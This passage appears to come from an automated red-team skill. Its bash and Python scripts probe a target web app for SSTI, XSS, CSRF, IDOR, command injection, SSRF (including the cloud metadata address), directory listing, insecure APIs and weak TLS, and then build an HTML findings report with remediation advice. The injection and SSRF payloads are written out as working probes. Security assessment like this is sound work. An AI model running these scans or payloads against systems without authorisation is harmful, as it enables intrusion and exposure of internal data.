for PROBE in "${SSTI_PROBES[@]}"; do
  ENCODED=$(python3 -c "import urllib.parse; print(urllib.parse.quote('${PROBE}'))")
  RESPONSE=$(curl -sk --max-time 10 "${BASE_URL}/?q=${ENCODED}&search=${ENCODED}&name=${ENCODED}")
  if echo "$RESPONSE" | grep -qE '\b49\b|7777777'; then
    echo "SSTI_DETECTED: $PROBE"
    python3 -c "
import json
data = json.load(open('/tmp/rt_vulns_${PORT_TAG}.json'))
data.append({'type':'SSTI','severity':'Critical','location':'/?q=','payload':'${PROBE}','evidence':'Expression evaluated to 49'})
json.dump(data,open('/tmp/rt_vulns_${PORT_TAG}.json','w'),indent=2)
"
  fi
done
```

#### W5.2 — Reflected XSS

```python
import subprocess, json, urllib.parse

BASE_URL = open('/tmp/rt_base_url.txt').read().strip()
PORT_TAG = BASE_URL.split(':')[-1]
MARKER   = 'xsstest7f3a2b'
XSS_PAYLOADS = [
    f'<script>alert("{MARKER}")</script>',
    f'"><img src=x onerror=alert("{MARKER}")>',
    f"'><svg onload=alert('{MARKER}')>",
]
forms    = json.load(open(f'/tmp/rt_forms_{PORT_TAG}.json'))
findings = []
TIMEOUT  = 10

# Test URL params
for payload in XSS_PAYLOADS:
    enc = urllib.parse.quote(payload)
    r   = subprocess.run(['curl','-sk','--max-time',str(TIMEOUT),f'{BASE_URL}/?q={enc}&search={enc}'],
                         capture_output=True, text=True)
    if MARKER in r.stdout:
        findings.append({'type':'Reflected XSS','severity':'Critical',
                         'location':f'{BASE_URL}/?q=','payload':payload,'evidence':'Marker unescaped in response'})
        print(f"XSS URL PARAM: {payload[:60]}")
        break

# Test forms
for form in forms[:10]:
    action = form['action']
    if not action.startswith('http'):
        action = BASE_URL.rstrip('/') + '/' + action.lstrip('/')
    method = form['method']
    fields = {f['name']: XSS_PAYLOADS[0] for f in form.get('fields',[]) if f.get('name')}
    if not fields: continue
    for payload in XSS_PAYLOADS:
        data = urllib.parse.urlencode({k: payload for k in fields})
        r    = subprocess.run(['curl','-sk','-X',method,'--data',data,'--max-time',str(TIMEOUT),action],
                              capture_output=True, text=True)
        if MARKER in r.stdout:
            findings.append({'type':'Reflected XSS','severity':'Critical',
                             'location':action,'payload':payload,'evidence':'Marker reflected in form response'})
            print(f"XSS FORM: {action}")
            break

existing = json.load(open(f'/tmp/rt_vulns_{PORT_TAG}.json'))
json.dump(existing + findings, open(f'/tmp/rt_vulns_{PORT_TAG}.json','w'), indent=2)
print(f"XSS findings: {len(findings)}")
```

#### W5.3 — CSRF Detection

```python
import json

BASE_URL = open('/tmp/rt_base_url.txt').read().strip()
PORT_TAG = BASE_URL.split(':')[-1]
forms    = json.load(open(f'/tmp/rt_forms_{PORT_TAG}.json'))
findings = []

for form in forms:
    if form['method'] not in ['POST','PUT','DELETE','PATCH']:
        continue
    field_names = [(f.get('name','') or '').lower() for f in form.get('fields',[])]
    csrf_tokens = ['csrf','token','_token','nonce','authenticity','xsrf','__requestverificationtoken']
    if not any(tok in name for name in field_names for tok in csrf_tokens):
        findings.append({'type':'CSRF','severity':'High','location':form['action'],
                         'method':form['method'],'evidence':'No CSRF token in POST form'})
        print(f"CSRF: {form['action']} [{form['method']}]")

existing = json.load(open(f'/tmp/rt_vulns_{PORT_TAG}.json'))
json.dump(existing + findings, open(f'/tmp/rt_vulns_{PORT_TAG}.json','w'), indent=2)
print(f"CSRF findings: {len(findings)}")
```

#### W5.4 — IDOR Detection

```python
import subprocess, re, json

BASE_URL  = open('/tmp/rt_base_url.txt').read().strip()
PORT_TAG  = BASE_URL.split(':')[-1]
endpoints = open(f'/tmp/rt_endpoints_{PORT_TAG}.txt').readlines()
findings  = []
TIMEOUT   = 10

candidates = [u.strip() for u in endpoints
              if re.search(r'(/|=)(\d{1,8}|[a-f0-9]{8,36})(/|$|\?|&)', u.strip())]

for url in candidates[:20]:
    modified = re.sub(r'(\d+)', lambda m: str(int(m.group())+1), url, count=1)
    if modified == url:
        continue
    r1 = subprocess.run(['curl','-sk','-o','/dev/null','-w','%{http_code}','--max-time',str(TIMEOUT), url],
                        capture_output=True, text=True).stdout.strip()
    r2 = subprocess.run(['curl','-sk','-o','/dev/null','-w','%{http_code}','--max-time',str(TIMEOUT), modified],
                        capture_output=True, text=True).stdout.strip()
    if r1 == '200' and r2 == '200':
        findings.append({'type':'IDOR','severity':'High','location':url,
                         'evidence':f'Both {url} and {modified} return 200'})
        print(f"IDOR CANDIDATE: {url} → {modified}")

existing = json.load(open(f'/tmp/rt_vulns_{PORT_TAG}.json'))
json.dump(existing + findings, open(f'/tmp/rt_vulns_{PORT_TAG}.json','w'), indent=2)
print(f"IDOR findings: {len(findings)}")
```

#### W5.5 — Command Injection (Time-based)

```bash
BASE_URL=$(cat /tmp/rt_base_url.txt)
PORT_TAG=$(echo $BASE_URL | grep -oP ':\K[0-9]+$')

CMD_PARAMS=$(grep -oP '[?&][a-z_]*(cmd|exec|command|ping|host|ip|file|path|dir|run|shell|query)[a-z_]*=' \
             /tmp/rt_endpoints_${PORT_TAG}.txt 2>/dev/null \
             | sed 's/^[?&]//' | cut -d= -f1 | sort -u | head -10)

for PARAM in $CMD_PARAMS; do
  START=$(date +%s%3N)
  curl -sk --max-time 15 "${BASE_URL}/?${PARAM}=127.0.0.1%26sleep%203" -o /dev/null
  END=$(date +%s%3N)
  ELAPSED=$(( END - START ))
  if [ "$ELAPSED" -gt 2500 ]; then
    echo "CMD_INJECTION: param=$PARAM elapsed=${ELAPSED}ms"
    python3 -c "
import json
data=json.load(open('/tmp/rt_vulns_${PORT_TAG}.json'))
data.append({'type':'Command Injection','severity':'Critical','location':'/?${PARAM}=',
             'payload':'sleep 3','evidence':'${ELAPSED}ms delay'})
json.dump(data,open('/tmp/rt_vulns_${PORT_TAG}.json','w'),indent=2)
"
  fi
done
```

#### W5.6 — SSRF Detection

```bash
BASE_URL=$(cat /tmp/rt_base_url.txt)
PORT_TAG=$(echo $BASE_URL | grep -oP ':\K[0-9]+$')

SSRF_PARAMS=$(grep -oP '[?&][a-z_]*(url|uri|redirect|callback|webhook|fetch|src|dest|target|host|endpoint|return)[a-z_]*=' \
              /tmp/rt_endpoints_${PORT_TAG}.txt 2>/dev/null \
              | sed 's/^[?&]//' | cut -d= -f1 | sort -u | head -10)

INTERNAL_PROBES=("http://127.0.0.1/" "http://169.254.169.254/latest/meta-data/" "http://localhost:80/")

for PARAM in $SSRF_PARAMS; do
  for PROBE in "${INTERNAL_PROBES[@]}"; do
    ENC=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$PROBE'))")
    RESP=$(curl -sk --max-time 10 -w "\n%{http_code}" "${BASE_URL}/?${PARAM}=${ENC}")
    STATUS=$(echo "$RESP" | tail -1)
    BODY=$(echo "$RESP" | head -n -1 | tr '[:upper:]' '[:lower:]')

    if echo "$BODY" | grep -qE "ami-id|instance-id|root:x:|iam/security|local-ipv4"; then
      echo "SSRF_CONFIRMED: param=$PARAM probe=$PROBE"
      python3 -c "
import json
data=json.load(open('/tmp/rt_vulns_${PORT_TAG}.json'))
data.append({'type':'SSRF','severity':'Critical','location':'/?${PARAM}=',
             'payload':'$PROBE','evidence':'Internal content returned'})
json.dump(data,open('/tmp/rt_vulns_${PORT_TAG}.json','w'),indent=2)
"
    elif [ "$STATUS" = "200" ]; then
      echo "SSRF_POTENTIAL: param=$PARAM probe=$PROBE (200 — verify manually)"
    fi
  done
done
```

#### W5.7 — Directory Listing Check

```python
import subprocess, json

BASE_URL = open('/tmp/rt_base_url.txt').read().strip()
PORT_TAG = BASE_URL.split(':')[-1]
dirs     = json.load(open(f'/tmp/rt_dirs_{PORT_TAG}.json'))
findings = []

for d in [x for x in dirs if x['status'] == 200]:
    try:
        r = subprocess.run(['curl','-sk','--max-time','10', d['url']],
                           capture_output=True, text=True)
        body = r.stdout.lower()
        if any(sig in body for sig in ['index of /','parent directory','[dir]','directory listing for']):
            findings.append({'type':'Directory Listing','severity':'High',
                             'location':d['url'],'evidence':'Directory index returned'})
            print(f"DIR_LISTING: {d['url']}")
    except:
        pass

existing = json.load(open(f'/tmp/rt_vulns_{PORT_TAG}.json'))
json.dump(existing + findings, open(f'/tmp/rt_vulns_{PORT_TAG}.json','w'), indent=2)
print(f"Directory listing findings: {len(findings)}")
```

#### W5.8 — Insecure API Endpoints

```python
import subprocess, json, re

BASE_URL  = open('/tmp/rt_base_url.txt').read().strip()
PORT_TAG  = BASE_URL.split(':')[-1]
findings  = []
TIMEOUT   = 10

try:
    raw = open(f'/tmp/rt_endpoints_{PORT_TAG}.txt').read()
    apis = [u.strip() for u in raw.splitlines()
            if re.search(r'/api/|/v[0-9]+/|/graphql|/rest/', u, re.I)]
except:
    apis = []

SENSITIVE_KW = ['password','secret','token','api_key','private','ssn','credit_card',
                'email','phone','address','salary','ssn','dob','bearer']

for api in apis[:30]:
    try:
        r = subprocess.run(['curl','-sk','-w','\n%{http_code}','--max-time',str(TIMEOUT), api],
                           capture_output=True, text=True)
        lines  = r.stdout.strip().split('\n')
        status = lines[-1]
        body   = '\n'.join(lines[:-1]).lower()
        if status == '200':
            hits = [kw for kw in SENSITIVE_KW if kw in body]
            if hits:
                findings.append({'type':'Insecure API — Sensitive Data','severity':'Critical',
                                 'location':api,'evidence':f'Fields: {hits}'})
            else:
                findings.append({'type':'Insecure API — Unauthenticated Access','severity':'Medium',
                                 'location':api,'evidence':'200 without auth'})
        for method in ['PUT','DELETE','PATCH']:
            r2 = subprocess.run(['curl','-sk','-X',method,'-w','\n%{http_code}','--max-time',str(TIMEOUT), api],
                                capture_output=True, text=True)
            verb_status = r2.stdout.strip().split('\n')[-1]
            if verb_status in ['200','201']:
                findings.append({'type':f'Dangerous HTTP Method ({method})','severity':'High',
                                 'location':api,'evidence':f'{method} returned {verb_status}'})
    except:
        pass

existing = json.load(open(f'/tmp/rt_vulns_{PORT_TAG}.json'))
json.dump(existing + findings, open(f'/tmp/rt_vulns_{PORT_TAG}.json','w'), indent=2)
print(f"API findings: {len(findings)}")
```

#### W5.9 — SSL/TLS Misconfiguration

```bash
BASE_URL=$(cat /tmp/rt_base_url.txt)
PORT_TAG=$(echo $BASE_URL | grep -oP ':\K[0-9]+$')
TARGET=$(cat /tmp/rt_target.txt)
PROTOCOL=$(python3 -c "print('$(cat /tmp/rt_base_url.txt)'.split('://')[0])")

if [[ "$PROTOCOL" == "https" ]]; then
  echo "▶ SSL/TLS scan on port $PORT_TAG"
  nmap --script ssl-enum-ciphers -p "$PORT_TAG" "$TARGET" \
       -oN /tmp/rt_ssl_${PORT_TAG}.txt 2>&1

  echo | openssl s_client -connect "${TARGET}:${PORT_TAG}" -servername "$TARGET" 2>/dev/null \
       | openssl x509 -noout -text > /tmp/rt_cert_${PORT_TAG}.txt 2>&1

  python3 << PYEOF
import re, json

PORT_TAG = '${PORT_TAG}'
findings = []

try:
    ssl_out  = open(f'/tmp/rt_ssl_{PORT_TAG}.txt').read()
    cert_out = open(f'/tmp/rt_cert_{PORT_TAG}.txt').read()
except:
    ssl_out = cert_out = ''

if re.search(r'SSLv2|SSLv3|TLSv1\.0\b|TLSv1\.1\b', ssl_out):
    protos = re.findall(r'(SSLv[23]|TLSv1\.[01])', ssl_out)
    findings.append({'type':'Weak TLS Protocol','severity':'High',
                     'location':f'Port {PORT_TAG}','evidence':f'Protocols: {list(set(protos))}'})

weak = re.findall(r'\b(RC4|DES|3DES|NULL|EXPORT|MD5|anon)\b', ssl_out)
if weak:
    findings.append({'type':'Weak TLS Cipher','severity':'High',
                     'location':f'Port {PORT_TAG}','evidence':f'Ciphers: {list(set(weak))}'})

if 'self-signed' in cert_out.lower() or 'unable to get local issuer' in cert_out:
    findings.append({'type':'Self-Signed Certificate','severity':'Medium',
                     'location':f'Port {PORT_TAG}','evidence':'Certificate not trusted by public CA'})

existing = json.load(open(f'/tmp/rt_vulns_{PORT_TAG}.json'))
json.dump(existing + findings, open(f'/tmp/rt_vulns_{PORT_TAG}.json','w'), indent=2)
print(f"SSL/TLS findings: {len(findings)}")
PYEOF
else
  echo "▶ SSL/TLS check skipped — port $PORT_TAG is HTTP"
fi
```

---

### Step W6 — Merge Data Leaks + Header Findings into Vuln File

```python
import json, os

BASE_URL = open('/tmp/rt_base_url.txt').read().strip()
PORT_TAG = BASE_URL.split(':')[-1]

vulns = json.load(open(f'/tmp/rt_vulns_{PORT_TAG}.json'))

# Add data leaks
try:
    leaks = json.load(open(f'/tmp/rt_leaks_{PORT_TAG}.json'))
    for leak in leaks:
        fname = leak.get('file','')
        sev = 'Critical' if any(k in fname for k in ['.env','.git','config','credential','secret','sql','key']) \
              else 'High' if any(k in fname for k in ['phpinfo','server-status','swagger','actuator']) \
              else 'Low'
        vulns.append({'type':'Sensitive File Exposed','severity':sev,
                      'location':leak['url'],'evidence':f"{leak.get('size',0)} bytes returned"})
except:
    pass

# Add header findings
try:
    hf = json.load(open(f'/tmp/rt_header_findings_{PORT_TAG}.json'))
    for h in hf:
        vulns.append({'type':h.get('type','Header Issue'),'severity':h.get('severity','Medium'),
                      'location':BASE_URL,'evidence':h.get('header', h.get('value',''))})
except:
    pass

json.dump(vulns, open(f'/tmp/rt_vulns_{PORT_TAG}.json','w'), indent=2)
print(f"Total web findings for port {PORT_TAG}: {len(vulns)}")
```

---

## PHASE 4 — Final Consolidated HTML Report

After completing all phases for all ports, generate the HTML report and save it to disk.
The report file path is `/tmp/rt_report_<TARGET>.html`. Print the path when done so the
operator knows where to find it.

```python
import json, os, re, html as html_module
from datetime import datetime

# ── Load all scan data ────────────────────────────────────────────────────────

TARGET   = open('/tmp/rt_target.txt').read().strip()
DATE     = open('/tmp/rt_date.txt').read().strip()
SAFE_T   = re.sub(r'[^\w\-.]', '_', TARGET)
OUT_PATH = f'/tmp/rt_report_{SAFE_T}.html'

try:    services  = json.load(open('/tmp/rt_all_services.json'))
except: services  = []

try:    web_ports = json.load(open('/tmp/rt_web_ports.json'))
except: web_ports = []

# Per-port data aggregation
all_web_vulns   = []
all_dir_results = []
all_leak_results= []
all_sqli        = []
port_data       = {}   # keyed by str(port)

for wp in web_ports:
    pt = str(wp['port'])
    pd = {'vulns': [], 'dirs': [], 'leaks': [], 'sqli': [], 'auth': {}}
    try: pd['vulns']  = json.load(open(f'/tmp/rt_vulns_{pt}.json'))
    except: pass
    try: pd['dirs']   = json.load(open(f'/tmp/rt_dirs_{pt}.json'))
    except: pass
    try: pd['leaks']  = json.load(open(f'/tmp/rt_leaks_{pt}.json'))
    except: pass
    try: pd['auth']   = json.load(open(f'/tmp/rt_auth_{pt}.json'))
    except: pass
    try: pd['sqli']   = json.load(open(f'/tmp/rt_sqli_get_{pt}.json')) + json.load(open(f'/tmp/rt_sqli_post_{pt}.json'))
    except: pass
    port_data[pt] = pd
    all_web_vulns   += pd['vulns']
    all_dir_results += pd['dirs']
    all_leak_results+= pd['leaks']
    all_sqli        += pd['sqli']

# CVE data (injected by Phase 2 if saved; otherwise empty placeholder)
try:    cve_data = json.load(open('/tmp/rt_cve_data.json'))
except: cve_data = []

def count_sev(lst, sev):
    return sum(1 for v in lst if v.get('severity','').lower() == sev.lower())

crit_n  = count_sev(all_web_vulns, 'Critical')
high_n  = count_sev(all_web_vulns, 'High')
med_n   = count_sev(all_web_vulns, 'Medium')
low_n   = count_sev(all_web_vulns, 'Low')
hidden_200 = [d for d in all_dir_results if d['status'] == 200]

sev_order = {'critical':0,'high':1,'medium':2,'low':3,'info':4}

def sev_badge(sev):
    s = (sev or 'info').lower()
    colours = {
        'critical': ('#fff','#c0392b'),
        'high':     ('#fff','#e67e22'),
        'medium':   ('#fff','#f39c12'),
        'low':      ('#fff','#27ae60'),
        'info':     ('#fff','#7f8c8d'),
    }
    fg, bg = colours.get(s, ('#fff','#7f8c8d'))
    label  = sev or 'Info'
    return f'<span class="badge" style="background:{bg};color:{fg}">{html_module.escape(label)}</span>'

def esc(v):
    return html_module.escape(str(v or '—'))

def status_badge(code):
    code = int(code)
    if code == 200:   bg, label = '#27ae60', '200 OK'
    elif code == 401: bg, label = '#8e44ad', '401 Auth'
    elif code == 403: bg, label = '#e67e22', '403 Forbidden'
    elif code in (301,302,307): bg, label = '#2980b9', f'{code} Redirect'
    else:             bg, label = '#7f8c8d', str(code)
    return f'<span class="badge" style="background:{bg};color:#fff">{label}</span>'

REC_MAP = {
    'SSTI':                    'Sanitize all template inputs; use a sandboxed engine.',
    'Reflected XSS':           'Encode all user-reflected output; implement a strict CSP.',
    'CSRF':                    'Add anti-CSRF tokens to every state-changing form.',
    'IDOR':                    'Enforce object-level authorization on all resource endpoints.',
    'SSRF':                    'Whitelist outbound destinations; block RFC-1918 ranges.',
    'Command Injection':       'Never pass user input to shell commands; sanitize all inputs.',
    'Directory Listing':       'Disable directory indexes in the web server config.',
    'Sensitive File Exposed':  'Remove from web root immediately; add to .gitignore.',
    'Weak TLS Protocol':       'Disable TLS < 1.2; enforce TLS 1.3 where possible.',
    'Weak TLS Cipher':         'Remove RC4/DES/3DES/NULL/EXPORT ciphers from the cipher suite.',
    'Self-Signed Certificate': 'Replace with a certificate from a trusted public CA.',
    'Missing Security Header': 'Add the missing header to all HTTP responses.',
    'Server Version Disclosure':'Remove version info from Server / X-Powered-By headers.',
    'Insecure API — Sensitive Data':      'Require authentication; mask sensitive fields in responses.',
    'Insecure API — Unauthenticated Access': 'Enforce authentication/authorisation on all API endpoints.',
}

# ── HTML Template ─────────────────────────────────────────────────────────────

def nav_link(href, label):
    return f'<a href="#{href}">{label}</a>'

# Donut chart via inline SVG (pure, no JS dependency)
def donut_svg(c, h, m, l):
    total = c + h + m + l or 1
    segments = [
        (c, '#c0392b', 'Critical'),
        (h, '#e67e22', 'High'),
        (m, '#f39c12', 'Medium'),
        (l, '#27ae60', 'Low'),
    ]
    cx, cy, r, sw = 60, 60, 45, 22
    circumference = 2 * 3.14159 * r
    offset = 0
    arcs = []
    for count, colour, _ in segments:
        frac  = count / total
        dash  = frac * circumference
        arcs.append(
            f'<circle cx="{cx}" cy="{cy}" r="{r}" fill="none" stroke="{colour}" '
            f'stroke-width="{sw}" stroke-dasharray="{dash:.2f} {circumference:.2f}" '
            f'stroke-dashoffset="-{offset:.2f}" transform="rotate(-90 {cx} {cy})"/>'
        )
        offset += dash
    legend = ''.join(
        f'<div class="legend-item"><span class="legend-dot" style="background:{col}"></span>{lbl}: <strong>{cnt}</strong></div>'
        for cnt, col, lbl in segments
    )
    return f'''
<div class="donut-wrap">
  <svg viewBox="0 0 120 120" width="130" height="130">
    {''.join(arcs)}
    <text x="{cx}" y="{cy+5}" text-anchor="middle" font-size="18" font-weight="bold" fill="var(--text)">{c+h+m+l}</text>
    <text x="{cx}" y="{cy+18}" text-anchor="middle" font-size="8" fill="var(--muted)">findings</text>
  </svg>
  <div class="legend">{legend}</div>
</div>'''

# Stat card
def stat_card(value, label, colour='var(--accent)'):
    return f'''
<div class="stat-card">
  <div class="stat-value" style="color:{colour}">{esc(value)}</div>
  <div class="stat-label">{esc(label)}</div>
</div>'''

# Section header
def section(anchor, icon, title):
    return f'<h2 id="{anchor}" class="section-title"><span class="sec-icon">{icon}</span>{title}</h2>'

# Table helpers
def th(*cols):
    return '<thead><tr>' + ''.join(f'<th>{c}</th>' for c in cols) + '</tr></thead>'

def tr(*cells):
    return '<tr>' + ''.join(f'<td>{c}</td>' for c in cells) + '</tr>'

# ── Build HTML ────────────────────────────────────────────────────────────────

# Navigation sidebar entries
nav_items = [
    ('summary',  '📋', 'Executive Summary'),
    ('ports',    '🔓', 'Open Ports'),
    ('cves',     '🛡️',  'CVE Findings'),
]
for wp in web_ports:
    nav_items.append((f'web_{wp["port"]}', '🌐', f'Web :{wp["port"]}'))
nav_items.append(('recommendations', '📌', 'Recommendations'))

sidebar_html = '\n'.join(
    f'<li><a href="#{a}"><span>{i}</span>{l}</a></li>'
    for a, i, l in nav_items
)

# ── Summary section ───────────────────────────────────────────────────────────

summary_cards = (
    stat_card(sum(1 for s in services if s['proto']=='tcp'), 'Open TCP Ports', '#2980b9') +
    stat_card(sum(1 for s in services if s['proto']=='udp'), 'Open UDP Ports', '#8e44ad') +
    stat_card(len(services),  'Services Found',    '#16a085') +
    stat_card(len(web_ports), 'Web Ports Assessed','#2980b9') +
    stat_card(len(all_dir_results), 'Paths Probed',    '#7f8c8d') +
    stat_card(len(hidden_200),      'Accessible Paths', '#27ae60') +
    stat_card(len(all_leak_results),'Sensitive Files Exposed', '#c0392b') +
    stat_card(len(all_sqli),        'SQLi Findings',    '#c0392b')
)

summary_section = f'''
{section("summary", "📋", "Executive Summary")}
<div class="card">
  <div class="summary-top">
    <div>
      <table class="info-table">
        <tr><th>Target</th><td><code>{esc(TARGET)}</code></td></tr>
        <tr><th>Scan Date</th><td>{esc(DATE)}</td></tr>
        <tr><th>Skill</th><td>red-team-full (unified pipeline)</td></tr>
        <tr><th>Web Ports</th><td>{esc(len(web_ports))}</td></tr>
      </table>
    </div>
    {donut_svg(crit_n, high_n, med_n, low_n)}
  </div>
  <div class="stat-grid">{summary_cards}</div>
  <div class="severity-bar-wrap">
    <div class="severity-bar">
      {"".join(f'<div style="flex:{n};background:{c}" title="{l}: {n}"></div>' for n,c,l in [(crit_n,"#c0392b","Critical"),(high_n,"#e67e22","High"),(med_n,"#f39c12","Medium"),(low_n,"#27ae60","Low")] if n)}
    </div>
    <div class="severity-bar-labels">
      {"".join(f'<span style="color:{c}">{l} ({n})</span>' for n,c,l in [(crit_n,"#c0392b","Critical"),(high_n,"#e67e22","High"),(med_n,"#f39c12","Medium"),(low_n,"#27ae60","Low")])}
    </div>
  </div>
</div>'''

# ── Open ports section ────────────────────────────────────────────────────────

port_rows = ''
for s in sorted(services, key=lambda x: x['port']):
    is_web  = any(w['port'] == s['port'] for w in web_ports)
    web_tag = '<span class="badge" style="background:#2980b9;color:#fff">🌐 Web</span>' if is_web else '—'
    port_rows += tr(
        f'<strong>{esc(s["port"])}</strong>',
        esc(s['proto'].upper()),
        f'<code>{esc(s["service"])}</code>',
        esc(s['product'] or 'Unknown'),
        web_tag
    )

ports_section = f'''
{section("ports", "🔓", "Open Ports & Services")}
<div class="card">
  <table class="data-table">
    {th("Port","Proto","Service","Product / Version","Web?")}
    <tbody>{port_rows}</tbody>
  </table>
</div>'''

# ── CVE section ───────────────────────────────────────────────────────────────

if cve_data:
    cve_rows = ''
    for c in sorted(cve_data, key=lambda x: sev_order.get(x.get('severity','info').lower(), 4)):
        cve_rows += tr(
            esc(c.get('port','')), esc(c.get('service','')), esc(c.get('version','')),
            f'<a href="https://nvd.nist.gov/vuln/detail/{esc(c.get("cve_id",""))}" target="_blank"><code>{esc(c.get("cve_id",""))}</code></a>',
            esc(c.get('cvss','')), sev_badge(c.get('severity','')),
            esc(c.get('description','')),
            '<span class="badge" style="background:#c0392b;color:#fff">Yes</span>' if c.get('exploit') else '—',
            esc(c.get('fix',''))
        )
    cve_body = f'<table class="data-table">{th("Port","Service","Version","CVE ID","CVSS","Severity","Description","Exploit","Fix")}<tbody>{cve_rows}</tbody></table>'
else:
    cve_body = '<p class="muted">CVE research results will appear here. Populate <code>/tmp/rt_cve_data.json</code> during Phase 2 with keys: port, service, version, cve_id, cvss, severity, description, exploit (bool), fix.</p>'

cve_section = f'''
{section("cves", "🛡️", "CVE Findings — Network Services")}
<div class="card">{cve_body}</div>'''

# ── Web application sections (one per port) ───────────────────────────────────

web_sections_html = ''

for wp in web_ports:
    pt   = str(wp['port'])
    pd   = port_data.get(pt, {})
    vulns = sorted(pd.get('vulns', []), key=lambda x: sev_order.get(x.get('severity','info').lower(), 4))
    dirs  = pd.get('dirs', [])
    sqli  = pd.get('sqli', [])
    auth  = pd.get('auth', {})
    leaks = pd.get('leaks', [])

    # Auth summary bar
    auth_type = auth.get('auth_type', 'none')
    auth_bar  = f'''
<div class="auth-bar">
  <span><strong>Auth Type:</strong> <code>{esc(auth_type)}</code></span>
  <span><strong>Login Forms:</strong> {esc(auth.get("form_count",0))}</span>
</div>'''

    # Vulnerability table
    if vulns:
        vuln_rows = ''
        for i, v in enumerate(vulns, 1):
            rec = REC_MAP.get(v.get('type',''), 'Review and remediate.')
            vuln_rows += tr(
                str(i),
                f'<strong>{esc(v.get("type","?"))}</strong>',
                sev_badge(v.get('severity','')),
                f'<code class="location">{esc(v.get("location","—")[:70])}</code>',
                esc(v.get('evidence','—')[:100]),
                esc(rec)
            )
        vuln_table = f'''
<h3 class="sub-title">🛡️ Vulnerability Findings <span class="count-pill">{len(vulns)}</span></h3>
<table class="data-table">
  {th("#","Type","Severity","Location","Evidence","Recommendation")}
  <tbody>{vuln_rows}</tbody>
</table>'''
    else:
        vuln_table = '<p class="muted">✅ No vulnerabilities detected for this port.</p>'

    # SQLi table
    if sqli:
        sqli_rows = ''.join(tr(
            esc(sq.get('vector','?')),
            f'<code class="location">{esc(sq.get("url","?")[:70])}</code>',
            f'<code>{esc(sq.get("param","—"))}</code>',
            esc(sq.get('evidence','?')[:80]),
            sev_badge('Critical')
        ) for sq in sqli)
        sqli_table = f'''
<h3 class="sub-title">💉 SQL Injection Findings <span class="count-pill critical-pill">{len(sqli)}</span></h3>
<table class="data-table">
  {th("Vector","URL / Endpoint","Parameter","Evidence","Severity")}
  <tbody>{sqli_rows}</tbody>
</table>'''
    else:
        sqli_table = ''

    # Sensitive files table
    if leaks:
        leak_rows = ''
        for lk in leaks:
            fname = lk.get('file','')
            sev   = 'Critical' if any(k in fname for k in ['.env','.git','config','credential','secret','sql','key']) \
                    else 'High'   if any(k in fname for k in ['phpinfo','server-status','swagger','actuator']) \
                    else 'Low'
            leak_rows += tr(
                f'<a href="{esc(lk.get("url",""))}" target="_blank"><code>{esc(lk.get("url",""))}</code></a>',
                f'<code>{esc(fname)}</code>',
                f'{esc(lk.get("size",0))} bytes',
                sev_badge(sev)
            )
        leak_table = f'''
<h3 class="sub-title">🗂️ Sensitive Files Exposed <span class="count-pill critical-pill">{len(leaks)}</span></h3>
<table class="data-table">
  {th("URL","File","Size","Severity")}
  <tbody>{leak_rows}</tbody>
</table>'''
    else:
        leak_table = ''

    # Discovered paths table
    notable = sorted(
        [d for d in dirs if d['status'] in [200,401,403]],
        key=lambda x: (x.get('depth',0), x['status'])
    )[:50]

    if notable:
        def path_note(d):
            if d['status']==200 and any(k in d['path'] for k in ['.env','.git','config','credential','backup','dump','secret','key']):
                return '<span style="color:#c0392b;font-weight:600">⚠ Sensitive path exposed</span>'
            if d['status']==401: return '🔐 Auth required'
            if d['status']==403: return '⚠ Forbidden (exists)'
            return '✅ Accessible'

        dir_rows = ''.join(tr(
            str(d.get('depth',0)),
            f'<code>{esc(d["path"])}</code>',
            status_badge(d['status']),
            f'{esc(d.get("size",0))} B',
            path_note(d)
        ) for d in notable)

        dir_table = f'''
<h3 class="sub-title">📂 Discovered Paths
  <span class="count-pill">{len(notable)} notable</span>
  <span class="muted" style="font-size:0.8rem;font-weight:400"> / {len(dirs)} total probed</span>
</h3>
<table class="data-table">
  {th("Depth","Path","Status","Size","Classification")}
  <tbody>{dir_rows}</tbody>
</table>'''
    else:
        dir_table = ''

    web_sections_html += f'''
{section(f"web_{wp['port']}", "🌐", f"Web Application — {esc(wp['base_url'])} ({esc(wp['product'])})")}
<div class="card">
  {auth_bar}
  {vuln_table}
  {sqli_table}
  {leak_table}
  {dir_table}
</div>'''

# ── Recommendations section ───────────────────────────────────────────────────

recs = [
    ('critical', '#c0392b', 'Fix Immediately', [
        'Remove all sensitive files exposed from web root (.env, .git, config, credentials).',
        'Fix all confirmed SQL injection — switch to parameterised queries / prepared statements.',
        'Patch SSTI — sanitize and escape every user-supplied value before template rendering.',
        'Remediate Command Injection — never pass user input to shell commands.',
        'Fix SSRF — whitelist outbound destinations; block RFC-1918 / loopback ranges.',
        'Patch all Critical-rated CVEs on network services.',
    ]),
    ('high', '#e67e22', 'Fix This Sprint', [
        'Add CSRF tokens to all state-changing forms.',
        'Enforce object-level authorisation on every resource endpoint (IDOR).',
        'Disable directory listing on all web directories.',
        'Upgrade TLS to 1.2+ minimum; remove RC4/DES/3DES/NULL ciphers.',
        'Remove dangerous HTTP methods (PUT/DELETE/PATCH) from endpoints that do not need them.',
        'Replace self-signed TLS certificates with ones from a trusted public CA.',
        'Encode all reflected user output and enforce a strict Content-Security-Policy (XSS).',
    ]),
    ('medium', '#f39c12', 'Fix This Quarter', [
        'Add all missing security response headers: CSP, HSTS, X-Frame-Options, X-Content-Type-Options.',
        'Remove version disclosure from Server and X-Powered-By headers.',
        'Disable or firewall UDP services not required by the business.',
        'Restrict access to admin, actuator, and management endpoints by IP.',
        'Patch all High-rated CVEs on network services.',
    ]),
]

rec_html = ''
for cls, colour, title, items in recs:
    items_html = ''.join(f'<li>{esc(item)}</li>' for item in items)
    rec_html += f'''
<div class="rec-block" style="border-left:4px solid {colour}">
  <h3 style="color:{colour};margin:0 0 0.5rem">{title}</h3>
  <ul class="rec-list">{items_html}</ul>
</div>'''

recommendations_section = f'''
{section("recommendations", "📌", "Prioritised Recommendations")}
<div class="card">{rec_html}</div>'''

# ── Assemble full HTML ────────────────────────────────────────────────────────

html_out = f'''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Red Team Report — {esc(TARGET)}</title>
<style>
  :root {{
    --bg:       #0d1117;
    --surface:  #161b22;
    --surface2: #21262d;
    --border:   #30363d;
    --text:     #e6edf3;
    --muted:    #8b949e;
    --accent:   #58a6ff;
    --red:      #c0392b;
    --orange:   #e67e22;
    --yellow:   #f39c12;
    --green:    #27ae60;
  }}
  *, *::before, *::after {{ box-sizing: border-box; margin: 0; padding: 0; }}
  body {{
